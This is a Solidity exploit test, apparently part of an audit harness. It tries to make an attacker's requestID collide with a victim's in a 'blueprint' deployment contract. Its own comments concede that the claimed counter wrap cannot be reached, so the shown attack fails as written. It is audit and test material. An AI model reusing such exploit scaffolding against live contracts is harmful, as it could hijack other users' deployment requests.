// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9003_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Whitelist the attacker so the whitelisted path is usable.
        blueprint.addWhitelistAddress(attacker);

        // Victim creates a legitimate deployment request (counter becomes 1).
        bytes32 victimProject = keccak256("victimProject");
        vm.prank(victim);
        bytes32 victimReq = blueprint.createProjectIDAndDeploymentRequest(
            victimProject, "victimProposal", "victimURL"
        );

        // Attacker attempts to collide the requestID via the claimed counter wrap.
        // The counter is only 1 and cannot reach type(uint256).max through real calls,
        // so this path cannot reproduce the collision.
        vm.prank(attacker);
        bytes32 hijackReq = blueprint.createAgentWithWhitelistUsers(
            victimProject, "victimProposal", address(0), "victimURL", 0
        );

        // Assert the harmful outcome: attacker's requestID collides with victim's.
        assertEq(hijackReq, victimReq, "requestID collision did not occur");
    }
}
